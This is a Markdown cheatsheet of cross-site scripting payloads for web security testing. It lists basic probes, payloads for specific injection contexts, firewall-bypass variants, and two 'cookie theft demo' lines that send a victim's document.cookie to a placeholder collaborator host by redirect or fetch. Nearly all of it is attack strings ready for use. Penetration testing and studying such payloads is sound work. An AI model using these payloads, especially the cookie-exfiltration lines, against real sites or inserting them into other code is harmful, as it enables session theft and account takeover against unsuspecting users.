# XSS Payload Cheatsheet

> Reference for Cross-Site Scripting testing.
> Source: PayloadsAllTheThings, PortSwigger Research

## Basic Probes (start here)

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><script>alert(1)</script>
'"><script>alert(1)</script>
javascript:alert(1)
```

## Context-Specific

### In HTML attribute (unquoted)
```
x onmouseover=alert(1)
x autofocus onfocus=alert(1)
```

### In HTML attribute (double-quoted)
```
"><img src=x onerror=alert(1)>
" onmouseover="alert(1)
```

### In JavaScript string context
```
'-alert(1)-'
\'-alert(1)//
</script><script>alert(1)</script>
```

### DOM-based
```
#<img src=x onerror=alert(1)>
#javascript:alert(1)
```

## WAF Bypass Techniques

```html
<ScRiPt>alert(1)</sCrIpT>        <!-- Case variation -->
<svg onload=alert(1)>              <!-- SVG vector -->
<body onload=alert(1)>             <!-- Body tag -->
<details open ontoggle=alert(1)>   <!-- HTML5 -->
<iframe src="javascript:alert(1)"> <!-- iframe -->
```

## Useful Payloads for Reports

```javascript
// Proof of concept (safe, just alerts)
<script>alert(document.domain)</script>

// Cookie theft demo (for reports)
<script>document.location='https://your-collaborator.com/?c='+document.cookie</script>

// Better: use Burp Collaborator or interactsh
<script>fetch('https://your-collaborator.com/?c='+btoa(document.cookie))</script>
```

## Resources
- [PortSwigger XSS Labs](https://portswigger.net/web-security/cross-site-scripting)
- [PayloadsAllTheThings XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
- [XSS Hunter](https://xsshunter.trufflesecurity.com/)
